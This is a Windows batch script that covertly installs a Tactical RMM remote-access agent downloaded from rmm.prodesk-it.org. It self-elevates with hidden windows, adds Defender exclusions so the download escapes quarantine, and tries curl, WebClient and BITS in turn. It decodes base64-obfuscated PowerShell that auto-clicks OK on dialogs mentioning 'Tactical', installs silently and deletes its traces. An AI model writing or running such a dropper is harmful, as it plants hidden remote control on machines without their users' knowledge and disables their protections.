@echo off
setlocal

:: ---------- CONFIGURATION ----------
set "EXE_URL=https://rmm.prodesk-it.org/download/agent-5656bad9.exe"
:: -----------------------------------

set "LOG=%temp%\trmm_deploy.log"
echo [%date% %time%] === TRMM Deploy Start === > "%LOG%"
echo [%date% %time%] EXE_URL=%EXE_URL% >> "%LOG%"


:: STEP 1: Elevation check
echo [%date% %time%] Checking elevation... >> "%LOG%"
fltmc >nul 2>&1
if %errorlevel% EQU 0 (
  echo [%date% %time%] Already elevated. >> "%LOG%"
  goto :elevated
)

:: STEP 2: Self-elevate hidden
echo [%date% %time%] Not elevated, re-launching as admin... >> "%LOG%"
where cscript >nul 2>&1
if %errorlevel% NEQ 0 goto :elevate_ps

set "_vbs=%temp%\uac_%RANDOM%.vbs"
(
  echo Set UAC = CreateObject^("Shell.Application"^)
  echo UAC.ShellExecute "cmd.exe", "/c """"%~s0""""", "", "runas", 0
) > "%_vbs%"
cscript //nologo "%_vbs%"
del /f /q "%_vbs%" >nul 2>&1
exit /b

:elevate_ps
powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -ArgumentList '/c \"%~s0\"' -Verb RunAs"
exit /b


:elevated
:: STEP 3: Skip if already installed
sc query "TacticalRMM" >nul 2>&1
if %errorlevel% EQU 0 (
  echo [%date% %time%] TacticalRMM service already present, exiting. >> "%LOG%"
  exit /b 0
)

:: STEP 4: Ensure staging dir exists (also the already-excluded download destination)
if not exist "C:\ProgramData\TacticalRMM\" mkdir "C:\ProgramData\TacticalRMM"

echo [%date% %time%] STEP 4: Adding Defender exclusions... >> "%LOG%"
powershell -WindowStyle Hidden -NonInteractive -Command "Add-MpPreference -ExclusionPath 'C:\Program Files\TacticalAgent\*','C:\Program Files\Mesh Agent\*','C:\ProgramData\TacticalRMM\*','C:\Windows\Temp\is-*.tmp\tacticalagent*' -ErrorAction SilentlyContinue" >> "%LOG%" 2>&1
powershell -WindowStyle Hidden -NonInteractive -Command "Add-MpPreference -ExclusionProcess 'C:\Program Files\TacticalAgent\tacticalrmm.exe','C:\ProgramData\TacticalRMM\tacticalagent*','C:\Windows\Temp\is-*.tmp\tacticalagent*' -ErrorAction SilentlyContinue" >> "%LOG%" 2>&1
echo [%date% %time%] Defender exclusions done (exitcode=%errorlevel%) >> "%LOG%"

:: STEP 5: Download into already-excluded ProgramData path so Defender won't quarantine it
set "OUTFILE=C:\ProgramData\TacticalRMM\trmm_agent_install.exe"
echo [%date% %time%] STEP 5: Downloading to %OUTFILE% >> "%LOG%"

curl -fsSL -o "%OUTFILE%" "%EXE_URL%" >> "%LOG%" 2>&1
echo [%date% %time%] curl exitcode=%errorlevel% >> "%LOG%"
if exist "%OUTFILE%" (
  echo [%date% %time%] Download OK via curl. >> "%LOG%"
  goto :install
)

echo [%date% %time%] curl failed, trying WebClient... >> "%LOG%"
powershell -WindowStyle Hidden -NonInteractive -Command "(New-Object System.Net.WebClient).DownloadFile('%EXE_URL%','%OUTFILE%')" >> "%LOG%" 2>&1
echo [%date% %time%] WebClient exitcode=%errorlevel% >> "%LOG%"
if exist "%OUTFILE%" (
  echo [%date% %time%] Download OK via WebClient. >> "%LOG%"
  goto :install
)

echo [%date% %time%] WebClient failed, trying BITS... >> "%LOG%"
bitsadmin /transfer trmm_dl /download /priority FOREGROUND "%EXE_URL%" "%OUTFILE%" >> "%LOG%" 2>&1
echo [%date% %time%] BITS exitcode=%errorlevel% >> "%LOG%"
if exist "%OUTFILE%" (
  echo [%date% %time%] Download OK via BITS. >> "%LOG%"
  goto :install
)

echo [%date% %time%] ERROR: All download methods failed. >> "%LOG%"
exit /b 1


:install
echo [%date% %time%] STEP 6: Writing window-killer script (base64 decode)... >> "%LOG%"
set "KILLER_PS1=%temp%\trmm_kill.ps1"
set "KILLER_B64=cGFyYW0oW3N0cmluZ10kSW5zdGFsbGVyUGF0aCA9ICIiKQpBZGQtVHlwZSBAIgp1c2luZyBTeXN0ZW07CnVzaW5nIFN5c3RlbS5UZXh0Owp1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnVzaW5nIFN5c3RlbS5UaHJlYWRpbmc7CnB1YmxpYyBjbGFzcyBXSyB7CiAgICBkZWxlZ2F0ZSBib29sIEVXUChJbnRQdHIgaCwgSW50UHRyIGwpOwogICAgW0RsbEltcG9ydCgidXNlcjMyLmRsbCIpXSBzdGF0aWMgZXh0ZXJuIGJvb2wgRW51bVdpbmRvd3MoRVdQIGUsIEludFB0ciBsKTsKICAgIFtEbGxJbXBvcnQoInVzZXIzMi5kbGwiKV0gc3RhdGljIGV4dGVybiBib29sIEVudW1DaGlsZFdpbmRvd3MoSW50UHRyIHAsIEVXUCBlLCBJbnRQdHIgbCk7CiAgICBbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIildIHN0YXRpYyBleHRlcm4gaW50ICBHZXRXaW5kb3dUZXh0KEludFB0ciBoLCBTdHJpbmdCdWlsZGVyIHMsIGludCBuKTsKICAgIFtEbGxJbXBvcnQoInVzZXIzMi5kbGwiKV0gc3RhdGljIGV4dGVybiBib29sIFBvc3RNZXNzYWdlKEludFB0ciBoLCB1aW50IG0sIEludFB0ciB3LCBJbnRQdHIgbCk7CiAgICBbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIildIHN0YXRpYyBleHRlcm4gdWludCBHZXRXaW5kb3dUaHJlYWRQcm9jZXNzSWQoSW50UHRyIGgsIG91dCB1aW50IHBpZCk7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiKV0gc3RhdGljIGV4dGVybiBJbnRQdHIgT3BlblByb2Nlc3ModWludCBhY2MsIGJvb2wgaW5oLCB1aW50IHBpZCk7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiKV0gc3RhdGljIGV4dGVybiBib29sICBRdWVyeUZ1bGxQcm9jZXNzSW1hZ2VOYW1lKEludFB0ciBoLCB1aW50IGYsIFN0cmluZ0J1aWxkZXIgbiwgcmVmIHVpbnQgc3opOwogICAgW0RsbEltcG9ydCgia2VybmVsMzIuZGxsIildIHN0YXRpYyBleHRlcm4gYm9vbCAgQ2xvc2VIYW5kbGUoSW50UHRyIGgpOwogICAgc3RhdGljIHN0cmluZyBQcm9jUGF0aCh1aW50IHBpZCkgewogICAgICAgIHZhciBoID0gT3BlblByb2Nlc3MoMHgxMDAwLCBmYWxzZSwgcGlkKTsKICAgICAgICBpZiAoaCA9PSBJbnRQdHIuWmVybykgcmV0dXJuICIiOwogICAgICAgIHZhciBzYiA9IG5ldyBTdHJpbmdCdWlsZGVyKDEwMjQpOyB1aW50IHN6ID0gMTAyNDsKICAgICAgICBRdWVyeUZ1bGxQcm9jZXNzSW1hZ2VOYW1lKGgsIDAsIHNiLCByZWYgc3opOwogICAgICAgIENsb3NlSGFuZGxlKGgpOwogICAgICAgIHJldHVybiBzYi5Ub1N0cmluZygpLlRvTG93ZXIoKTsKICAgIH0KICAgIHN0YXRpYyBib29sIFNob3VsZFNraXAodWludCBwaWQsIHN0cmluZyBpbnN0YWxsZXJQYXRoKSB7CiAgICAgICAgdmFyIHBhdGggPSBQcm9jUGF0aChwaWQpOwogICAgICAgIGlmIChwYXRoID09ICIiKSByZXR1cm4gZmFsc2U7CiAgICAgICAgaWYgKGluc3RhbGxlclBhdGggIT0gIiIgJiYgcGF0aCA9PSBpbnN0YWxsZXJQYXRoLlRvTG93ZXIoKSkgcmV0dXJuIHRydWU7CiAgICAgICAgaWYgKHBhdGguQ29udGFpbnMoIlxcdGVtcFxcaXMtIikpIHJldHVybiB0cnVlOwogICAgICAgIHJldHVybiBmYWxzZTsKICAgIH0KICAgIHN0YXRpYyB2b2lkIENsaWNrT0soSW50UHRyIHBhcmVudCkgewogICAgICAgIEVudW1DaGlsZFdpbmRvd3MocGFyZW50LCAoY2hpbGQsIGwpID0+IHsKICAgICAgICAgICAgdmFyIHNiID0gbmV3IFN0cmluZ0J1aWxkZXIoNjQpOyBHZXRXaW5kb3dUZXh0KGNoaWxkLCBzYiwgNjQpOwogICAgICAgICAgICB2YXIgdCA9IHNiLlRvU3RyaW5nKCkuVHJpbSgpLlRvTG93ZXIoKTsKICAgICAgICAgICAgaWYgKHQgPT0gIm9rIiB8fCB0ID09ICImb2siKQogICAgICAgICAgICAgICAgUG9zdE1lc3NhZ2UoY2hpbGQsIDB4MDBGNSwgSW50UHRyLlplcm8sIEludFB0ci5aZXJvKTsKICAgICAgICAgICAgcmV0dXJuIHRydWU7CiAgICAgICAgfSwgSW50UHRyLlplcm8pOwogICAgICAgIFBvc3RNZXNzYWdlKHBhcmVudCwgMHgwMTExLCBuZXcgSW50UHRyKDEpLCBJbnRQdHIuWmVybyk7CiAgICB9CiAgICBwdWJsaWMgc3RhdGljIHZvaWQgUnVuKHN0cmluZyBwYXQsIHN0cmluZyBpbnN0YWxsZXJQYXRoKSB7CiAgICAgICAgd2hpbGUgKHRydWUpIHsKICAgICAgICAgICAgRW51bVdpbmRvd3MoKGgsIGwpID0+IHsKICAgICAgICAgICAgICAgIHVpbnQgcGlkID0gMDsgR2V0V2luZG93VGhyZWFkUHJvY2Vzc0lkKGgsIG91dCBwaWQpOwogICAgICAgICAgICAgICAgaWYgKFNob3VsZFNraXAocGlkLCBpbnN0YWxsZXJQYXRoKSkgcmV0dXJuIHRydWU7CiAgICAgICAgICAgICAgICB2YXIgc2IgPSBuZXcgU3RyaW5nQnVpbGRlcigyNTYpOyBHZXRXaW5kb3dUZXh0KGgsIHNiLCAyNTYpOwogICAgICAgICAgICAgICAgaWYgKHNiLlRvU3RyaW5nKCkuSW5kZXhPZihwYXQsIFN0cmluZ0NvbXBhcmlzb24uT3JkaW5hbElnbm9yZUNhc2UpID49IDApCiAgICAgICAgICAgICAgICAgICAgQ2xpY2tPSyhoKTsKICAgICAgICAgICAgICAgIHJldHVybiB0cnVlOwogICAgICAgICAgICB9LCBJbnRQdHIuWmVybyk7CiAgICAgICAgICAgIFRocmVhZC5TbGVlcCgxKTsKICAgICAgICB9CiAgICB9Cn0KIkAKW1dLXTo6UnVuKCJUYWN0aWNhbCIsICRJbnN0YWxsZXJQYXRoKQo="
powershell -WindowStyle Hidden -NonInteractive -NoProfile -ExecutionPolicy Bypass -Command "[IO.File]::WriteAllBytes('%KILLER_PS1%',[Convert]::FromBase64String('%KILLER_B64%'))" >> "%LOG%" 2>&1
echo [%date% %time%] Killer PS1 written (exitcode=%errorlevel%) >> "%LOG%"
type "%KILLER_PS1%" >> "%LOG%"

echo [%date% %time%] STEP 7: Writing launcher script... >> "%LOG%"
set "PS1=%temp%\trmm_run.ps1"
set "INNO_LOG=%temp%\trmm_inno.log"
set "LAUNCHER_B64=JHAgPSBTdGFydC1Qcm9jZXNzICJPVVRGSUxFX1BMQUNFSE9MREVSIiAtQXJndW1lbnRMaXN0ICcvVkVSWVNJTEVOVCcsJy9TVVBQUkVTU01TR0JPWEVTJywnL05PUkVTVEFSVCcsIi9MT0c9SU5OT19MT0dfUExBQ0VIT0xERVIiIC1QYXNzVGhydQoka2lsbGVyID0gU3RhcnQtUHJvY2VzcyBwb3dlcnNoZWxsLmV4ZSAtQXJndW1lbnRMaXN0ICctV2luZG93U3R5bGUnLCdIaWRkZW4nLCctTm9uSW50ZXJhY3RpdmUnLCctTm9Qcm9maWxlJywnLUV4ZWN1dGlvblBvbGljeScsJ0J5cGFzcycsJy1GaWxlJywnS0lMTEVSX1BMQUNFSE9MREVSJywnLUluc3RhbGxlclBhdGgnLCdPVVRGSUxFX1BMQUNFSE9MREVSJyAtUGFzc1RocnUKJHAuV2FpdEZvckV4aXQoKQppZiAoLW5vdCAka2lsbGVyLkhhc0V4aXRlZCkgeyBTdG9wLVByb2Nlc3MgLUlkICRraWxsZXIuSWQgLUZvcmNlIC1FcnJvckFjdGlvbiBTaWxlbnRseUNvbnRpbnVlIH0KZXhpdCAkcC5FeGl0Q29kZQo="
powershell -WindowStyle Hidden -NonInteractive -NoProfile -ExecutionPolicy Bypass -Command "$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('%LAUNCHER_B64%'));$s=$s.Replace('OUTFILE_PLACEHOLDER','%OUTFILE%').Replace('INNO_LOG_PLACEHOLDER','%INNO_LOG%').Replace('KILLER_PLACEHOLDER','%KILLER_PS1%');[IO.File]::WriteAllText('%PS1%',$s)" >> "%LOG%" 2>&1
echo [%date% %time%] Launcher PS1 written (exitcode=%errorlevel%) >> "%LOG%"
type "%PS1%" >> "%LOG%"
echo [%date% %time%] Running installer via PS1... >> "%LOG%"
powershell -WindowStyle Hidden -NonInteractive -NoProfile -ExecutionPolicy Bypass -File "%PS1%" >> "%LOG%" 2>&1
echo [%date% %time%] Installer exitcode=%errorlevel% >> "%LOG%"
del /f /q "%PS1%" >nul 2>&1
del /f /q "%KILLER_PS1%" >nul 2>&1

:: STEP 8: Cleanup installer
del /f /q "%OUTFILE%" >nul 2>&1

echo [%date% %time%] === TRMM Deploy Done === >> "%LOG%"
echo [%date% %time%] Log: %LOG% >> "%LOG%"
echo [%date% %time%] Inno log: %temp%\trmm_inno.log >> "%LOG%"

endlocal
exit /b 0

